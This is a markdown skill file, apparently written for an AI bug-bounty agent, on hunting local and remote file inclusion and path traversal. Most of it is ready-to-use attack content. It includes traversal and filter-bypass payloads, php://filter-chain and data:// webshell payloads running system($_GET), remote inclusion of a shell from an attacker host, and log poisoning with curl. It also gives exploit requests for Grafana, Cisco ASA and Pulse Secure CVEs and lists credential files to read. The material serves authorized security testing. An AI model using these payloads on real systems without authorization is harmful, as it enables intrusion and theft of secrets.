---
name: hunt-lfi
description: "Hunt Local File Inclusion (LFI), Remote File Inclusion (RFI), and Path Traversal — /etc/passwd read, log poisoning → RCE, PHP filter-chain RCE (no upload needed), php:// / data:// / zip:// / phar:// wrappers, RFI via allow_url_include, directory traversal read/write/delete. Covers OOB/blind LFI confirmation and false-positive discipline. Use when hunting file-include or path-traversal bugs on any target."
sources: hackerone_public, synacktiv_research, portswigger_research
report_count: 40
---

# HUNT-LFI — Local / Remote File Inclusion & Path Traversal

## Crown Jewel Targets

LFI that reaches code execution is Critical. Pure file-read is High when it exposes secrets (`.env`, `wp-config.php`, private keys, cloud creds), Medium when it only reads non-sensitive files.

**Highest-value chains (in rough order of reliability in 2026):**
- **PHP filter-chain → RCE** — the modern default. A bare `php://filter` *file-read* primitive is upgraded to RCE with **no upload endpoint and no writable file** by chaining `iconv` conversions to forge an arbitrary PHP payload in-memory (Synacktiv, 2022). See the dedicated section below. This is the single most impactful thing to try and the most-missed.
- **Log poisoning → RCE** — inject PHP into an Apache/Nginx log (User-Agent / URL path), then include the log. Increasingly blocked by `open_basedir` and unreadable log perms, so verify the log is *readable* first.
- **PHP wrappers → source disclosure** — `php://filter/convert.base64-encode/resource=index.php` leaks source; read source to find more LFI sinks, secrets, and the include base path.
- **RFI → RCE** — when `allow_url_include=On`, `?file=http://OOB/shell.txt` pulls and executes remote code. Rare on modern configs but trivially Critical when present.
- **phar:// deserialization** — a crafted PHAR + any unserialize-on-metadata sink → object-injection RCE.
- **zip:// / data:// chains** and **session/upload poisoning** when filters block wrappers.

---

## OOB / Blind-LFI Confirmation Gate (Read First)

LFI is frequently **blind**: the included content is parsed/executed but never reflected, or the page swallows the file into a template you can't see. Do **not** claim LFI from indirect signals alone.

### What is NOT confirmation
- A different status code or error string for `../../etc/passwd` vs a normal value. The app may be string-matching `../` and returning a canned 403/500 without ever touching the filesystem.
- Your input **echoed back** inside an error message (e.g. `failed to open '/var/www/../../etc/passwd'`). That is the path *formatter*, not proof the file was read. A genuine read shows file **contents**, not your path.
- A page that "looks different." Reflected-input or WAF block pages produce diffs unrelated to a real read.

### What IS confirmation
- **Direct read:** actual file *contents* appear (real `root:x:0:0:` line, real PHP source after base64-decoding the filter output).
- **Blind read via OOB exfil:** use a php://filter or XXE-style chain whose payload performs a DNS/HTTP callback to your **Burp Collaborator** subdomain, or use an `expect://` / wrapper that triggers an outbound request. A unique-per-sink Collaborator hit (DNS + HTTP, with the server's source IP) proves the include ran.
- **Blind read via differential/timing:** include a file you *know* exists and is large (`/etc/passwd`) vs one that does not (`/etc/passwd_nope_<rand>`). Stable, repeatable response-length or latency delta = real filesystem access. Confirm with a third known-good path to rule out coincidence.

### Default workflow
1. Pick a **unique marker** target: prefer a file whose content you can fingerprint exactly (`/etc/passwd` → grep `^root:`). For blind, use a php://filter base64 read and decode — partial/truncated base64 still decodes to recognizable source.
2. Generate a sub-tagged Collaborator payload per sink (`lfi-page.<collab>`, `lfi-tpl.<collab>`) so callbacks identify which parameter fired.
3. Send, wait 30–120s, poll OOB.
4. Claim LFI **only** after a content match, a Collaborator callback, or a stable triple-confirmed timing/length delta. Echoed paths and lone status-code changes are retracted.

---

## Attack Surface Signals

### URL / Body Parameters
```
?page=  ?file=  ?path=  ?template=  ?view=  ?lang=  ?module=
?include=  ?doc=  ?load=  ?read=  ?content=  ?theme=  ?layout=
?component=  ?download=  ?img=  ?pdf=  ?report=  ?style=  ?dir=
JSON bodies: {"filename":...} {"template":...} {"path":...}
```

### Technology Stack Signals
| Signal | Vector |
|--------|--------|
| PHP (`X-Powered-By`, `.php`, PHPSESSID) | php:// filter-chain RCE, phar://, zip://, data:// |
| Apache/Nginx logs readable | Log poisoning → RCE (verify readability first) |
| Apache 2.4.49 / 2.4.50 (`Server:` banner) | CVE-2021-41773 / CVE-2021-42013 traversal → RCE |
| PHP-CGI on Windows (XAMPP, `php-cgi.exe`) | CVE-2024-4577 arg-injection → RCE |
| Java servlet (`/WEB-INF/`) | `WEB-INF/web.xml`, `classes/`, `application.properties` |
| Python Flask/Django | `/proc/self/environ`, `settings.py`, `SECRET_KEY` |
| Node.js file-serve / `res.sendFile`, `express.static` | path-traversal read, `require()` traversal |
| Windows IIS / .NET | `..\..\web.config`, `C:\Windows\win.ini`, machineKey |

---

## Step-by-Step Methodology

### Phase 1 — Identify Candidates
```bash
cat recon/$TARGET/urls.txt | gf lfi > recon/$TARGET/lfi-candidates.txt
grep -E "(\?|&)(page|file|path|template|view|lang|module|include|doc|load|read|content|download|img|pdf|report|dir)=" \
  recon/$TARGET/urls.txt
ffuf -u "https://$TARGET/FUZZ" -w ~/wordlists/lfi-paths.txt -mc 200,301,302
```

### Phase 2 — Path Traversal (read)
```bash
?file=../../../etc/passwd
?file=....//....//....//etc/passwd            # ../ stripping once → ....// survives
?file=..%2f..%2f..%2fetc%2fpasswd             # single URL-encode
?file=..%252f..%252f..%252fetc%252fpasswd     # double encode (decoded twice server-side)
?file=%2e%2e%2f%2e%2e%2fetc%2fpasswd          # encode dots too
?file=/etc/passwd%00.png                      # null byte — PHP < 5.3.4 only
?file=....\/....\/etc\/passwd                  # mixed slash
# Prefix-forced base (app prepends /var/www/): pad with extra ../, or absolute path if no prefix
# UTF-8 overlong: %c0%ae%c0%ae%2f  (legacy servers)
```
```bash
# Windows
?file=..\..\..\windows\win.ini
?file=..%5c..%5c..%5cwindows%5cwin.ini
?file=C:\inetpub\wwwroot\web.config
```

### Phase 3 — PHP Wrappers (source disclosure)
```bash
?file=php://filter/convert.base64-encode/resource=index.php   # decode base64 → source
?file=php://filter/read=string.rot13/resource=config.php
?file=php://filter/convert.base64-encode/resource=../app/Config.php
# Always base64-encode source reads: raw <?php ... ?> is parsed/swallowed and you see nothing.
```

### Phase 4 — PHP Filter-Chain → RCE (no upload, no writable file)
The modern flagship technique (Synacktiv, 2022). If you have a `php://`-capable LFI that *reads* a file, you can also *execute* attacker-chosen PHP. `iconv` charset conversions, chained inside `php://filter`, emit controlled bytes that prepend to the resource until a full `<?php ... ?>` payload is forged — then `include()` runs it. **No upload endpoint, no log access, no writable path required.**

```bash
# Generate the chain (public tool, no CVE — it abuses documented iconv behaviour):
#   git clone https://github.com/synacktiv/php_filter_chain_generator
python3 php_filter_chain_generator.py --chain '<?php system($_GET["c"]); ?>'
# Tool prints a long php://filter|convert.iconv.*|...|resource=php://temp string.
# Drop it into the sink:
?file=php://filter/convert.iconv.UTF8.CSISO2022KR|...<long-chain>...|convert.base64-decode/resource=php://temp&c=id
```
Notes / gotchas:
- Requires the include sink to accept the `php://filter` scheme (most LFI sinks calling `include`/`require`/`file_get_contents` on the param do).
- Payloads get **long** (10–50KB). If the param is length-capped or WAF-blocked on size, move it to a POST body, or use a minimal payload (`<?=`shorthand`?>`).
- For blind targets, set the chain payload to a Collaborator callback (`<?php file_get_contents("http://x.<collab>/".`id`);?>`) to confirm execution OOB.
- This works even when log poisoning fails (unreadable logs, `open_basedir`). Try it whenever you have a php:// filter read.

### Phase 5 — Code-Execution Wrappers (config prerequisites)
```bash
# data:// — executes inline; REQUIRES allow_url_include=On
?file=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+&c=id   # <?php system($_GET['c']);?>

# php://input — body is treated as the included resource; ALSO REQUIRES allow_url_include=On
#   POST ?file=php://input    body: <?php system($_GET['c']); ?>
#   (Same prerequisite as data://. Do NOT assume this works on default PHP config.)

# expect:// — direct command exec; requires the (rare) expect extension loaded
?file=expect://id
```

### Phase 6 — Remote File Inclusion (RFI)
RFI = the include target is a **remote URL**. Prerequisite: `allow_url_include=On` (and `allow_url_fopen=On`). Off by default on modern PHP, but still seen on legacy/misconfigured hosts.
```bash
# Host a payload you control, then:
?file=http://OOB-HOST/shell.txt          # shell.txt contains <?php system($_GET['c']); ?>
?file=https://OOB-HOST/shell.txt?
?file=ftp://OOB-HOST/shell.txt
# Detection without RCE: point at a Burp Collaborator HTTP URL. A callback (server IP) = the
# include fetched remotely → RFI confirmed even if execution is blocked. No callback = not RFI.
# Bypass appended extension (?file=$x.".php"): trailing ? or # to truncate, or ?file=http://OOB/shell
```

### Phase 7 — Log Poisoning → RCE
```bash
# Step 1: inject PHP into a log the include can read
curl -s "https://$TARGET/" -H "User-Agent: <?php system(\$_GET['c']); ?>"
# Step 2: include it (verify the log is readable first — read it plain before poisoning)
?file=../../../var/log/apache2/access.log&c=id
?file=../../../var/log/nginx/access.log&c=id
?file=/proc/self/fd/0&c=id                  # stdin fd (varies)
# Candidate logs: /var/log/apache2/access.log /var/log/httpd/access_log
#   /var/log/nginx/access.log /var/log/auth.log (SSH user poisoning) /proc/self/environ
```

### Phase 8 — Session / Upload Poisoning
```bash
# PHP session: set payload in a stored field (username/profile), then include the session file
?file=/var/lib/php/sessions/sess_<PHPSESSID>&c=id
?file=/tmp/sess_<PHPSESSID>&c=id
# phar:// object injection (needs an unserialize-on-metadata sink + any file upload):
?file=phar:///var/www/uploads/evil.jpg     # JPEG magic bytes prepended to a PHAR
# zip:// — archive containing the target, or a symlink to /etc/passwd
?file=zip:///var/www/uploads/a.zip%23path/inside.txt
```

### Phase 8b — Archive-extraction & image-processing sinks (no `?file=` needed)
Two LFI/traversal surfaces that are not query-parameter file reads:
- **Zip Slip / tar-symlink escape** — a server that untars/unzips a user-supplied archive follows `../../` entry names or embedded symlinks (tar preserves them) to read/write outside the extraction dir. Craft an archive entry named `../../../etc/cron.d/x`, or a symlink pointing at `/etc/passwd`; confirm by writing a unique canary outside the upload dir. Disclosed: reports/1439593, reports/733072, reports/822262.
- **ImageMagick coder read-sink** — image convert/thumbnail/avatar features read local files via MSL/MVG coders even with no file parameter: filename/label `label:@/etc/passwd`, or an MSL payload (`<image xlink:href="msl:/etc/passwd">`) plus `msl:`/`ephemeral:` pseudo-protocols (ImageTragick CVE-2016-3714 family).
- **ImageMagick CVE-2022-44268 (PNG `tEXt` profile leak)** — upload a crafted PNG whose `tEXt`/`profile` chunk names a local file (e.g. `/etc/passwd`); when the server *resizes/re-encodes* it, the output PNG embeds the file's bytes in a raw-profile text chunk. Extract with `identify -verbose out.png` then `python -c "print(bytes.fromhex('<hex>'))"`. Blind-friendly: you never need reflection, just the processed image back. Disclosed: reports/1858574. Pairs with `hunt-file-upload`.

### Phase 9 — Automation (then manual-confirm everything)
```bash
ffuf -u "https://$TARGET/page.php?file=FUZZ" -w ~/wordlists/lfi.txt -mc all -fr "not found"
wfuzz -c -z file,/usr/share/wfuzz/wordlist/vulns/lfi.txt --hh <baseline-len> \
  "https://$TARGET/page.php?file=FUZZ"
dotdotpwn -m http -h $TARGET -o unix
# Burp: Intruder over the bypass table; Collaborator for blind/RFI confirmation.
```

---

## Named CVEs / Public Techniques (grounding)

Verified, correctly-attributed references for the patterns above:
- **PHP filter-chain to RCE** — Synacktiv research (2022); `php_filter_chain_generator`. Not a CVE; an abuse of documented `iconv` behaviour. The reason a bare file-read upgrades to Critical.
- **CVE-2021-41773** — Apache HTTP Server 2.4.49 path traversal (`%2e` in normalized path) → file read, and RCE when `mod_cgi` is enabled.
- **CVE-2021-42013** — Apache HTTP Server 2.4.50 incomplete fix for the above (double-encoded `%%32%65`) → traversal/RCE.
- **CVE-2024-4577** — PHP-CGI argument injection on Windows (Best-Fit encoding); reachable on XAMPP-style stacks, chains from file-serve to RCE.

> Grounding note: this skill is built from 40 disclosed LFI/path-traversal reports (see the paid-reports section below). When citing a specific HackerOne report in your write-up, link the exact report URL/ID you used — do **not** paraphrase a report ID from memory. A wrong ID is worse than none.

---

## Techniques From Disclosed Paid Reports (HackerOne)

Concrete, field-tested methods distilled from disclosed (mostly bountied) reports. Each is self-contained; manual-confirm per the OOB/validation gate above.

### T1 — Grafana plugin-path traversal (CVE-2021-43798) — unauth arbitrary read
Grafana 8.0.0–8.3.0 serves plugin assets at `/public/plugins/<id>/` and fails to sanitize traversal. **Unauthenticated**, pre-login.
```
GET /public/plugins/alertlist/../../../../../../../../etc/passwd
GET /public/plugins/graph/..%2f..%2f..%2f..%2f..%2f..%2f..%2fetc%2fgrafana%2fgrafana.ini
```
Any built-in plugin id works (`alertlist`, `graph`, `text`, `table-old`, `cloudwatch`, `mysql`, `postgres`, `prometheus`). High-value reads: `/etc/grafana/grafana.ini` (admin creds/secret_key), `/var/lib/grafana/grafana.db`, `conf/defaults.ini`. Fingerprint via `/login` footer version or `/api/health`. Disclosed: reports/1415820 ($1000).

### T2 — Perimeter-appliance traversal (Cisco ASA/FTD, Pulse Secure) — unauth, pre-auth
The highest-recurrence paid cluster in the corpus — scan every VPN/SSL-gateway in scope.
```
# Cisco ASA/FTD WebVPN — CVE-2020-3452 (read) / CVE-2020-3187 (delete)
GET /+CSCOT+/translation-table?type=mst&textdomain=/%2bCSCOE%2b/portal_inc.lua&default-language&lang=../+CSCOE+/files
GET /+CSCOT+/translation-table?type=mst&textdomain=/%2bCSCOE%2b/oem_customization&default-language&lang=../+CSCOE+/portal_inc.lua
# Cisco CVE-2018-0296 — dir listing / session disclosure
GET /+CSCOU+/../+CSCOE+/files/file_list.json?path=/sessions/
GET /+CSCOU+/../+CSCOE+/files/file_list.json?path=%2bCSCOE%2b
# Pulse Secure / Ivanti — CVE-2019-11510 (reads sessions → plaintext creds → RCE chain)
GET /dana-na/../dana/html5acc/guacamole/../../../../../../etc/passwd?/dana/html5acc/guacamole/
```
Fingerprint ASA via `/+CSCOE+/logon.html` and the `Server:` banner. CVE-2020-3452 reads only web-services FS (lua/config), not OS files — still leaks session/config. Disclosed: reports/1555015, 960082, 1234925 (CVE-2020-3452); 695427, 2375666 (CVE-2018-0296); 1555027, 1455266 (CVE-2020-3187 delete); 696276 (Pulse). Cross-ref `enterprise-vpn-attack`.

### T3 — Nginx off-by-slash / `alias` misconfig — path escape without `../`
When `location /assets { alias /home/dist/static/; }` lacks a trailing slash on the `location`, the prefix is string-concatenated and a request can escape the alias **with no traversal sequence** — just append after the prefix:
```
GET /assets../          → serves /home/dist/static/../  = /home/dist/
GET /assets../.env
GET /i../app/config.py   # location /i { alias /data/w3/images/; }
```
Test every static-prefix route by appending `../` immediately after the prefix (no slash between). Distinct from `../`-in-param traversal; WAFs rarely catch it. Disclosed: reports/1650273 ($1200), 1631350.

### T4 — Download / export / report API param traversal
A huge share of real LFI lives in download-style endpoints whose filename param is trusted. Hit these before fuzzing generic `?page=`:
```
GET /downloadForm?filename=../../../../etc/passwd                    # reports/1888808
GET /...?filePathDownload=../../../../etc/passwd                     # reports/1542734, 1626210 ($500)
GET /api/...?run_id=../../../../../etc/passwd   (Apache Airflow <2.6.3, authed)  # reports/2070212 ($540)
GET /export?path=....//....//etc/passwd   /report?file=  /attachment?name=
```
Signals: param names `filePathDownload`, `filename`, `run_id`, `path`, `attachment`, `report`, `export`, `doc`. Try the full encoding ladder (`....//`, `%252f`, `%2e%2e%2f`) and the required-base-folder bypass. Airflow's `run_id` shows even seemingly-opaque identifiers reach `os.path.join`.

### T5 — Package-registry / archive-metadata path-write (upload → write/read anywhere)
Services that extract uploaded archives or parse package metadata build filesystem paths from attacker-controlled fields → arbitrary file **write** (→ RCE) or **read**.
- **GitLab Nuget registry** — upload `.nupkg`; the embedded `.nuspec` `<id>`/path field carries `../../` → write a `.nupkg`-extension file anywhere the git user can write, used to read sensitive files. reports/822262 ($12000).
- **GitLab project/group import** — ① JSON-schema-validator misuse → arbitrary file read + SSRF (reports/1132378, $16000); ② `uploads.tar.gz` symlinks not stripped on untar → read any git-user-readable file (reports/1439593, $29000).
- **Generic Zip-Slip / tar-symlink** — archive entry named `../../../etc/cron.d/x`, or a symlink → `/etc/passwd`; tar preserves symlinks. Django `archive.extract` (`abspath` strips trailing sep → partial-path traversal, CVE-2021-3281 incomplete fix): reports/3328367. mbstream extract → root RCE: reports/3678395.
Confirm writes with a unique canary dropped **outside** the extraction dir; never overwrite real files.

### T6 — Windows traversal specifics (beyond `..\`)
Windows path handling has distinct bypasses missed by Unix-centric filters:
```
?file=..\..\..\windows\win.ini          ?file=..%5c..%5c..%5cwindows%5cwin.ini
?file=C:..\..\config.sys                 # drive-relative: "C:" + relative is NOT absolute (path.join quirk)
?file=\\attacker\share\x                 # UNC → SMB fetch (outbound auth leak / RFI-style)
?file=CON  PRN  AUX  NUL                  # device names survive path.normalize() → DoS / filter bypass
```
- **Device names (CON/PRN/AUX)** bypass Node `path.normalize()` traversal guards: reports/3160912.
- **Drive-letter `C:` not treated as special** by `path.join` → resolves to drive root, not relative: reports/2307225.
- **Unsanitized backslash** becomes a real separator on Windows even when `/` is filtered (Ruby Tempfile, curl/wcurl `get_url_filename`): reports/1131465, 3969820. Kibana CVE-2021-22151 fix assumed normalized traversal starts with `..` — false on Windows: reports/1353603.
When the target is IIS/.NET or any Windows host, always retry the Unix payload with `\` and `%5c`, and add device-name + drive-letter variants.

### T7 — Mobile deeplink / FileProvider traversal → private-file exfil
Native apps expose a `filename`/`path` deeplink param that reaches internal storage or a `FileProvider.openFile`. Craft a deeplink whose filename traverses into the app sandbox (auth tokens, config) or writes to a world-readable dir; a one-click deeplink then exfiltrates to an attacker site/app.
```
yourapp://save?filename=../../../../shared_prefs/auth.xml
yourapp://open?path=../databases/tokens.db
```
Disclosed: Slack Android directory traversal → auth-token disclosure reports/1378889 ($3500); Basecamp one-click private-data exfil reports/2553411; Evernote 2-click RCE reports/1377748; Owncloud `ReceiveExternalFilesActivity` reports/1650270; Nextcloud reports/1408692. Full exploitation → `hunt-android-deep` / `hunt-ios-redteam`.

### T8 — Java management-endpoint LFI (Jolokia `!` escape)
Jolokia/JMX-exec endpoints can be coaxed into reading local files; the `!` char escapes the Jolokia path-arg parser, defeating the slash-based routing and letting `/etc/passwd`, `/etc/crontab` through unauthenticated.
```
GET /jolokia/exec/com.sun.management:type=DiagnosticCommand/compilerDirectivesAdd/!/etc/passwd
```
Disclosed: reports/2778380. Look for `/jolokia/`, `/actuator/jolokia`, Hawtio consoles (cross-ref `hunt-springboot`).

---

## Sensitive Files to Read
```
# Linux
/etc/passwd  /etc/hosts  /etc/shadow (rarely readable)
/proc/self/environ  /proc/self/cmdline  /proc/self/status
/var/www/html/.env  /var/www/html/config.php  /var/www/html/wp-config.php
/home/*/.ssh/id_rsa  /root/.ssh/id_rsa  /root/.bash_history
/var/www/html/app/config/parameters.yml   # Symfony
.git/config  .git/HEAD  composer.json  package.json
# App / cloud secrets
/proc/self/environ  ~/.aws/credentials  ~/.docker/config.json  /run/secrets/*
# Windows / .NET
C:\Windows\win.ini  C:\inetpub\wwwroot\web.config  ..\..\web.config
C:\Windows\System32\inetsrv\config\applicationHost.config
```

---

## Bypass Table

| Filter | Bypass |
|--------|--------|
| Strips `../` once | `....//` or `..../\` (re-forms `../` after strip) |
| URL-decodes once | `%252f` (double-encode `/`), `%252e` for dots |
| Decodes once, blocks `..` | Encode dots: `%2e%2e%2f` / overlong `%c0%ae` (legacy) |
| Appends `.php` to input | `?` or `#` truncation; null byte `%00` (PHP < 5.3.4) |
| Blocks `php://` scheme | try `PHP://`, `pHp://`, or `data://` / `expect://` |
| Prepends fixed base dir | enough `../` to escape; or absolute path if no base prepend |
| Blocks `/etc/passwd` literal | path-truncation, `/etc/./passwd`, `/etc//passwd` |
| WAF on long filter-chains | move chain to POST body / minimize payload |
| Windows | `..\..\..\windows\win.ini`, `..%5c..%5c` |

---

## Chain Table

| LFI primitive | Chain to | Impact |
|---------------|----------|--------|
| `php://filter` read | **filter-chain RCE (Phase 4)** | RCE with no upload — **Critical** |
| File read | `.env` / `config.php` / `wp-config.php` | DB creds, API keys → backend takeover |
| File read | `/proc/self/environ`, `~/.aws/credentials` | env secrets, cloud keys → SSRF/IAM pivot |
| Remote URL include | RFI (`allow_url_include`) | direct RCE — **Critical** |
| File read + upload | phar:// / log / session poison | RCE — **Critical** |
| Source disclosure | full app source | hardcoded secrets, new sinks, machineKey |

---

## Validation Discipline

**Direct-read proof (not a false positive):**
- Show real *contents*, not your echoed path. `/etc/passwd` must contain a literal `root:x:0:0:root:/root:` line. Diff the response against a known-good param value — the delta must be the file body, not a WAF/error page.
- For source reads, the **base64 must decode to valid PHP**. A garbage/empty decode = no real read.
- Rule out reflection: confirm the marker text is not simply your input bounced back. Request `/etc/passwd` and `/etc/passwd_<rand>` (non-existent) — only the real file returns content.

**Blind / OOB proof:**
- No reflection? Use a php://filter-chain or RFI payload that calls back to a **unique Burp Collaborator subdomain**. Require a DNS + HTTP hit with the server's source IP before claiming the include executed. Sub-tag per sink.
- Timing/length blind: triple-confirm a stable delta (known-large file vs missing file vs second known file). One-off deltas are noise — retract.

**Partial / truncated reads:**
- Templating may HTML-escape or cut the file. Use `php://filter/convert.base64-encode` so even a truncated read decodes to recognizable bytes; report exactly what you recovered, not what you assume is there.

**RCE proof:** show command output you control — `id` / `whoami` / `hostname` reflected, or an OOB callback from inside the executed payload (`curl http://<collab>/`). "The payload was accepted" is not RCE.

**Severity:**
- Non-sensitive file read: **Medium**
- File read exposing DB creds / API keys / private keys / cloud creds: **High**
- RCE via filter-chain / RFI / log / session / phar / CVE: **Critical**

---

## PortSwigger gap-fill (2026-09-05)
**Required-base-folder validation bypass** — when the app insists the path starts with an expected
base dir, keep the base then traverse out: `filename=/var/www/images/../../../etc/passwd`. Combine
with the encoding ladder (`%2e%2e%2f`, double-encode, `..%c0%af`) and the null-byte extension bypass.

---

## Cutting-edge techniques (webhacklist.com corpus)

> Peer-voted top techniques and recent research. Fetch the URL when a technique looks directly applicable to a target.

### PHP filter chains: file read from error-based oracle (2023, top-10 #4)
- **What:** Exploit PHP filter chains to read arbitrary files even when there's no direct output — use error messages as a boolean oracle
- **When to use:** PHP target with `include()`/`file_get_contents()` where you control the path but can't see the output directly
- **Key insight:** chain PHP filters (`convert.iconv`, `convert.base64-encode`, `dechunk`) to construct arbitrary strings from error messages — the filter chain either succeeds or errors based on file content, enabling character-by-character blind file read without OOB
- URL: https://www.synacktiv.com/publications/php-filter-chains-file-read-from-error-based-oracle

### Python dirty arbitrary file write to RCE (2025)
- **What:** Escalate arbitrary file write on Python apps to RCE by writing `.so` files or overwriting `.pyc` bytecode
- **When to use:** target runs Python AND you have an arbitrary file write (path traversal on upload, etc.)
- **Key insight:** write a malicious `.so` to a directory in `sys.path` and it gets loaded on next `import`, OR overwrite a `.pyc` file to inject bytecode that executes on next module import. Both turn file-write → RCE without needing to write to web-accessible directories.
- URL: https://siunam321.github.io/research/python-dirty-arbitrary-file-write-to-rce-via-writing-shared-object-files-or-overwriting-bytecode-files/

### Disguises Zip Past Path Traversal (2025)
- **What:** Novel ZIP path traversal techniques that bypass common sanitization
- **When to use:** target accepts ZIP file uploads and extracts them server-side
- **Key insight:** ZIP entry names can use Unicode normalization, backslash-forward slash confusion, and symlink entries to bypass `../` filtering — the extraction library normalizes differently from the validation layer
- URL: https://blog.isec.pl/disguises-zip-past-path-traversal/

### CSPT2CSRF — Client-Side Path Traversal to CSRF (2024, Doyensec)
- **What:** Exploit client-side path traversal in JavaScript API calls to forge cross-site requests
- **When to use:** target's JavaScript constructs API URLs from user input (URL hash, query params, postMessage data)
- **Key insight:** if JS builds an API path like `fetch('/api/users/' + userId + '/profile')`, inject `../admin/deleteUser?id=victim` as userId — the browser resolves the `../` and sends the request to a different endpoint with the victim's session cookies. This turns a client-side path traversal into CSRF without any server-side vulnerability.
- URL: https://blog.doyensec.com/2024/07/02/cspt2csrf.html

### Write path traversal to RCE (2025, Diyan Apostolov)
- **What:** Systematic methodology for escalating arbitrary file write to RCE across different server stacks
- **When to use:** you have a path traversal on a file write/upload endpoint and need to escalate to RCE
- **Key insight:** per-stack RCE targets: PHP → write `.php` to webroot or `.ini` to `PHP_INI_SCAN_DIR`; Java → write `.jsp` to webapp dir or overwrite `.class`; Node → write to `node_modules/` or `.env`; Python → `.pyc`/`.so` overwrite; Ruby → write to `config/initializers/`
- URL: https://lab.ctbb.show/research/write-path-traversal-to-RCE-art-department

### Nginx alias traversal (2023, Hakai Security)
- **What:** Path traversal via misconfigured Nginx `alias` directive — a widespread misconfiguration
- **When to use:** target uses Nginx (check `Server:` header) with aliased locations
- **Key insight:** `location /static { alias /var/www/static/; }` — requesting `/static../etc/passwd` traverses out because the alias substitution doesn't enforce the trailing slash boundary. Automated detection: request `/<location>../<known-file>` for every path prefix found in the app.
- URL: https://labs.hakaioffsec.com/nginx-alias-traversal/

### PHP filters chain: constructing arbitrary strings (2022, Synacktiv)
- **What:** Use PHP filter chains to construct arbitrary file content from scratch, enabling LFI-to-RCE
- **When to use:** PHP target with `include()` or `file_get_contents()` on attacker-controlled path
- **Key insight:** chain `php://filter/convert.iconv.UTF8.CSISO2022KR|convert.base64-encode|...` to generate arbitrary bytes — this turns any LFI into RCE by constructing a PHP payload entirely from filter transformations, no writable directory needed
- URL: https://www.synacktiv.com/publications/php-filters-chain-what-is-it-and-how-to-use-it.html

### wrapwrap: PHP filters prefix+suffix wrapping (2023, Ambionics)
- **What:** Use PHP filters to wrap a file read with an arbitrary prefix and suffix — enables XXE, deserialization, and protocol-specific exploitation
- **When to use:** PHP target where you control the file path in `include()`/`file_get_contents()` and need to add content around the file read
- **Key insight:** `php://filter/...` chains can prepend `<?xml...<!DOCTYPE` and append `-->` around an arbitrary file read, turning a plain LFI into XXE on the file's content. Also enables wrapping file content in serialization format for deserialization attacks.
- URL: https://www.ambionics.io/blog/wrapwrap-php-filters-suffix

### From Arbitrary File Write to RCE in Restricted Rails Apps (2024)
- **What:** Exploit file write on Ruby on Rails apps to achieve RCE even in restricted environments
- **When to use:** target runs Rails AND you have arbitrary file write capability
- **Key insight:** write to `config/initializers/` (loaded on next restart), overwrite `Gemfile` + `Gemfile.lock` to pull a malicious gem, or write an ERB template that executes Ruby code on next render
- URL: https://blog.convisoappsec.com/en/from-arbitrary-file-write-to-rce-in-restricted-rails-apps/
